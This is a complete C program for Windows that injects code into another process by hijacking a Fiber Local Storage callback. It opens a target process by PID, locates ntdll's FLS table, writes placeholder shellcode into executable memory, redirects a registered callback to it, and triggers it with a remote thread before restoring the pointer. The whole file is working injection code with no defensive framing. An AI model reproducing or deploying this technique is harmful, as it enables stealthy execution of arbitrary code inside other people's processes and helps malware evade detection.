#include <windows.h>
#include <stdio.h>

unsigned char shellcode[] = "Shellcode goes here...";

typedef struct {
    ULONG_PTR lock;
    ULONG_PTR callback;
    ULONG_PTR context;
} FLS_CB_ENTRY;

#define CHUNK_HEADER 8

typedef struct {
    ULONG_PTR reserved;
    ULONG_PTR chunks[8];
    LIST_ENTRY thread_list;
    DWORD max_index;
} FLS_GLOBAL;

#define THREAD_BUCKETS_OFFSET 0x10

static BOOL rpm(HANDLE p, ULONG_PTR addr, PVOID buf, SIZE_T sz) {
    SIZE_T n;
    return ReadProcessMemory(p, (PVOID)addr, buf, sz, &n) && n == sz;
}

static ULONG_PTR ResolveFlsGlobal(void) {
    BYTE* code = (BYTE*)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlFlsFree");
    if (!code) return 0;
    for (int i = 0; i < 20; i++) {
        // LEA rcx, [rip+disp32]
        if (code[i] == 0x48 && code[i + 1] == 0x8D && code[i + 2] == 0x0D) {
            INT32 disp = *(INT32*)(code + i + 3);
            return (ULONG_PTR)(code + i + 7) + disp;
        }
    }
    return 0;
}

static void IdxToLocation(DWORD idx, int* bucket, DWORD* slot) {
    DWORD internal = idx + 0x10;
    DWORD b = 0, v = internal;
    while (v > 1) { v >>= 1; b++; }
    *bucket = (int)b - 4;
    *slot = internal ^ (1u << b);
}

int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("Usage: %s <pid>\n", argv[0]);
        return 1;
    }

    HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, atoi(argv[1]));
    if (!proc) {
        printf("OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    ULONG_PTR fls_addr = ResolveFlsGlobal();
    if (!fls_addr) {
        printf("cannot resolve FLS global\n");
        CloseHandle(proc);
        return 1;
    }

    FLS_GLOBAL fls = { 0 };
    if (!rpm(proc, fls_addr, &fls, sizeof(fls))) {
        printf("cannot read FLS global\n");
        CloseHandle(proc);
        return 1;
    }

    DWORD hijack_idx = 0;
    ULONG_PTR orig_cb = 0;
    ULONG_PTR cb_addr = 0;

    for (int bkt = 0; bkt < 8 && !orig_cb; bkt++) {
        if (!fls.chunks[bkt]) continue;

        DWORD count = 0;
        rpm(proc, fls.chunks[bkt], &count, sizeof(count));
        if (!count) continue;

        DWORD cap = 1u << (bkt + 4);
        DWORD scan = min(count, cap);
        SIZE_T sz = CHUNK_HEADER + scan * sizeof(FLS_CB_ENTRY);
        BYTE* raw = (BYTE*)malloc(sz);
        if (!raw) continue;
        rpm(proc, fls.chunks[bkt], raw, sz);

        FLS_CB_ENTRY* entries = (FLS_CB_ENTRY*)(raw + CHUNK_HEADER);
        for (DWORD s = 0; s < scan && !orig_cb; s++) {
            DWORD idx = ((1u << (bkt + 4)) | s) - 0x10;
            if (entries[s].callback && idx >= 1 && idx <= fls.max_index) {
                hijack_idx = idx;
                orig_cb = entries[s].callback;
                cb_addr = fls.chunks[bkt] + CHUNK_HEADER
                        + s * sizeof(FLS_CB_ENTRY)
                        + offsetof(FLS_CB_ENTRY, callback);
            }
        }
        free(raw);
    }

    if (!orig_cb) {
        printf("no FLS callbacks found\n");
        CloseHandle(proc);
        return 1;
    }
    printf("slot %u callback 0x%llx\n", hijack_idx, (unsigned long long)orig_cb);

    int bkt;
    DWORD slot;
    IdxToLocation(hijack_idx, &bkt, &slot);

    ULONG_PTR list_head = fls_addr + offsetof(FLS_GLOBAL, thread_list);
    ULONG_PTR cur = 0;
    rpm(proc, list_head, &cur, sizeof(cur));

    BOOL ready = FALSE;
    ULONG_PTR write_target = 0;

    for (int i = 0; cur && cur != list_head && i < 256; i++) {
        ULONG_PTR val_chunk = 0;
        rpm(proc, cur + THREAD_BUCKETS_OFFSET + bkt * sizeof(ULONG_PTR),
            &val_chunk, sizeof(val_chunk));

        if (val_chunk) {
            ULONG_PTR addr = val_chunk + (slot + 1) * sizeof(ULONG_PTR);
            ULONG_PTR val = 0;
            rpm(proc, addr, &val, sizeof(val));

            if (val) { ready = TRUE; break; }
            if (!write_target) write_target = addr;
        }
        rpm(proc, cur, &cur, sizeof(cur));
    }

    if (!ready && write_target) {
        ULONG_PTR one = 1;
        WriteProcessMemory(proc, (PVOID)write_target, &one, sizeof(one), NULL);
        ready = TRUE;
    }
    if (!ready) {
        printf("no thread data for slot %u\n", hijack_idx);
        CloseHandle(proc);
        return 1;
    }

    PVOID sc = VirtualAllocEx(proc, NULL, sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!sc) {
        printf("VirtualAllocEx failed: %lu\n", GetLastError());
        CloseHandle(proc);
        return 1;
    }
    WriteProcessMemory(proc, sc, shellcode, sizeof(shellcode), NULL);

    ULONG_PTR new_cb = (ULONG_PTR)sc;
    WriteProcessMemory(proc, (PVOID)cb_addr, &new_cb, sizeof(new_cb), NULL);

    printf("press enter to trigger\n");
    getchar();

    FARPROC pFlsFree = GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlFlsFree");
    HANDLE ht = CreateRemoteThread(proc, NULL, 0,
        (LPTHREAD_START_ROUTINE)pFlsFree,
        (LPVOID)(ULONG_PTR)hijack_idx, 0, NULL);
    if (ht) {
        WaitForSingleObject(ht, 5000);
        CloseHandle(ht);
    }

    Sleep(1000);
    WriteProcessMemory(proc, (PVOID)cb_addr, &orig_cb, sizeof(orig_cb), NULL);
    printf("done\n");

    CloseHandle(proc);
    return 0;
}
